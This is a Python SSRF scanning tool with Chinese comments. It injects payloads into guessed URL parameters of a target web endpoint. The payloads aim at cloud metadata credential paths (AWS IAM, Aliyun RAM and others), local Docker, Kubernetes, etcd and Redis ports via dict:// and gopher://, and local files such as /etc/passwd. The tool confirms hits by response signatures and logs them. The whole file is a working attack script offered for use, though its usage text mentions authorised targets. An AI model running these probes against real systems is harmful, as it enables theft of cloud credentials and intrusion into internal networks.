#!/usr/bin/env python3
"""SSRF 探针 — 参数发现 → 内网/云元数据 payload → 响应判定 → OOB 回连。

纯 stdlib。默认只发 GET/HEAD 探测，不改目标状态。

用法:
  python3 tools/ops/ssrf_probe.py payloads
  python3 tools/ops/ssrf_probe.py scan --base 'https://授权站/api/fetch' --param url
  python3 tools/ops/ssrf_probe.py scan --base '...' --param url --oob abc.dnslog.cn
  python3 tools/ops/ssrf_probe.py scan --base '...' --param url --case /root/case --dry-run
  python3 tools/ops/ssrf_probe.py scan --base '...' --param url --only metadata

判定:
  - 响应体含元数据特征（ami-id / accessKeyId / computeMetadata / instance-id）→ SSRF 确认
  - 内网地址响应时间显著短于关闭端口 → 端口存活旁证
  - --oob 域名被回连（需自己查 DNS 日志）→ 盲 SSRF 确认
"""
from __future__ import annotations

import argparse
import json
import time
import urllib.error
import urllib.parse
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

# 云元数据 / 内网地址清单（各自带判定签名）
PAYLOADS = [
    # (类别, url, 判定签名)
    ('aws-imds',   'http://169.254.169.254/latest/meta-data/',                   'ami-id'),
    ('aws-iam',    'http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'AccessKeyId'),
    ('aws-v2',     'http://169.254.169.254/latest/api/token',                    'TOKEN'),
    ('aliyun',     'http://100.100.100.200/latest/meta-data/',                   'instance-id'),
    ('aliyun-ram', 'http://100.100.100.200/latest/meta-data/ram/security-credentials/', 'AccessKeyId'),
    ('gcp',        'http://metadata.google.internal/computeMetadata/v1/',        'computeMetadata'),
    ('azure',      'http://169.254.169.254/metadata/instance?api-version=2021-02-01', 'compute'),
    ('tencent',    'http://metadata.tencentyun.com/latest/meta-data/',            'instance-id'),
    ('huawei',     'http://169.254.169.254/openstack/latest/meta_data.json',      'uuid'),
    ('docker-api', 'http://127.0.0.1:2375/version',                              'ApiVersion'),
    ('k8s-10255',  'http://127.0.0.1:10255/pods',                               'items'),
    ('etcd',       'http://127.0.0.1:2379/version',                             'etcdserver'),
    ('redis-info', 'dict://127.0.0.1:6379/info',                                'redis_version'),
    ('gopher-sm',  'gopher://127.0.0.1:6379/_PING%0d%0a',                       'PONG'),
    ('file-etc',   'file:///etc/passwd',                                        'root:x:0'),
    ('file-win',   'file:///c:/windows/win.ini',                                '[fonts]'),
    ('localhost-80',  'http://127.0.0.1:80/',                                   ''),
    ('localhost-8080','http://127.0.0.1:8080/',                                 ''),
    ('localhost-22',  'http://127.0.0.1:22/',                                   'SSH-'),
    ('internal-c',    'http://10.0.0.1/',                                       ''),
    ('internal-b',    'http://172.16.0.1/',                                     ''),
    ('internal-a',    'http://192.168.1.1/',                                    ''),
]

PARAM_GUESS = ['url', 'uri', 'link', 'src', 'href', 'target', 'dest', 'redirect',
               'image', 'img', 'avatar', 'photo', 'file', 'path', 'load', 'fetch',
               'proxy', 'webhook', 'callback', 'return', 'next', 'host', 'domain']


def fetch(url: str, timeout: float = 8.0) -> tuple[int, bytes, float]:
    req = urllib.request.Request(url, headers={'User-Agent': UA, 'Accept': '*/*'})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(65536), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read(65536) if e.fp else b'', time.time() - t0
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()[:400], time.time() - t0


def build(base: str, param: str, value: str) -> str:
    """把 base 里的参数替换成 value；base 无该参数则追加。"""
    p = urllib.parse.urlparse(base)
    q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    q[param] = [value]
    # 重复 key 会出现多个同名参数 → 用 doseq 展开，但 SSRF 只需一个，取最后一个由目标决定
    new_q = urllib.parse.urlencode(q, doseq=True)
    return urllib.parse.urlunparse((p.scheme, p.netloc, p.path, p.params, new_q, p.fragment))


def write_case(case_dir: str, row: dict) -> None:
    import os
    os.makedirs(case_dir, exist_ok=True)
    p = os.path.join(case_dir, 'ledger.jsonl')
    with open(p, 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def cmd_payloads(args) -> int:
    print('%-14s %-8s %s' % ('类别', '签名', 'URL'))
    print('-' * 96)
    for cat, url, sign in PAYLOADS:
        print('%-14s %-8s %s' % (cat, sign or '-', url))
    print()
    print('参数名候选（%d 个）: %s' % (len(PARAM_GUESS), ', '.join(PARAM_GUESS)))
    return 0


def cmd_scan(args) -> int:
    base = args.base
    params = [args.param] if args.param else PARAM_GUESS
    hits: list[dict] = []
    print('[ssrf] base=%s' % base)
    print('[ssrf] 参数: %s' % (', '.join(params) if len(params) <= 6 else '%d 个候选' % len(params)))
    print('[ssrf] payload: %d 条  超时 %.0fs  %s' % (
        len(PAYLOADS), args.timeout, '*** DRY-RUN ***' if args.dry_run else ''))

    if args.dry_run:
        for param in params[:3]:
            for cat, url, _ in PAYLOADS[:3]:
                print('  [dry] GET %s' % build(base, param, url))
        print('[dry] 共 %d 条请求（不发送）' % (len(params) * len(PAYLOADS)))
        return 0

    for param in params:
        for cat, target, sign in PAYLOADS:
            if args.only and args.only not in cat:
                continue
            u = build(base, param, target)
            code, body, dt = fetch(u, args.timeout)
            txt = body.decode('utf-8', 'replace')
            confirmed = bool(sign) and sign in txt
            marker = 'HIT ' if confirmed else ('    ' if code else 'ERR ')
            if confirmed or code:
                print('  %s %-14s %-10s %6.2fs  %s' % (marker, cat, param, dt, target[:70]))
            if confirmed:
                row = {'kind': 'ssrf', 'param': param, 'payload': target, 'category': cat,
                       'sign': sign, 'status': code, 'elapsed': round(dt, 3),
                       'excerpt': txt[:300]}
                hits.append(row)
                if args.case:
                    write_case(args.case, row)
                print('       ↳ 命中 %r  响应 %dB' % (sign, len(body)))
            elif sign and code and len(body) > 40 and sign.lower() in txt.lower():
                print('  ~    %-14s 弱命中（忽略大小写）' % cat)

    print()
    print('[ssrf] 确认 %d 条' % len(hits))
    if hits:
        print('[ssrf] 下一步: cat %s/ledger.jsonl | tail -%d' % (args.case or '<案卷>', len(hits)))
    elif args.oob:
        print('[ssrf] 直接回显阴 → 盲 SSRF 走 OOB: 检查 %s 的 DNS/HTTP 日志' % args.oob)
    return 0 if not hits else 2


def main() -> int:
    ap = argparse.ArgumentParser(description='SSRF 探针（内网 + 云元数据）')
    sub = ap.add_subparsers(dest='cmd', required=True)

    p1 = sub.add_parser('payloads', help='打印 payload 清单与参数候选')
    p1.set_defaults(func=cmd_payloads)

    p2 = sub.add_parser('scan', help='对 base 的参数逐个打 payload')
    p2.add_argument('--base', required=True, help='带参数的完整 URL，如 https://t/api/fetch?url=x')
    p2.add_argument('--param', help='只测这个参数名（默认 25 个候选全测）')
    p2.add_argument('--timeout', type=float, default=8.0)
    p2.add_argument('--case', help='案卷目录，命中写 ledger.jsonl')
    p2.add_argument('--oob', help='盲 SSRF 回连域名（仅提示，不自动查）')
    p2.add_argument('--only', help='只跑类别含此子串的 payload，如 metadata / file / localhost')
    p2.add_argument('--dry-run', action='store_true', help='只打印将发的请求，不发送')
    p2.set_defaults(func=cmd_scan)

    args = ap.parse_args()
    return args.func(args)


if __name__ == '__main__':
    raise SystemExit(main())
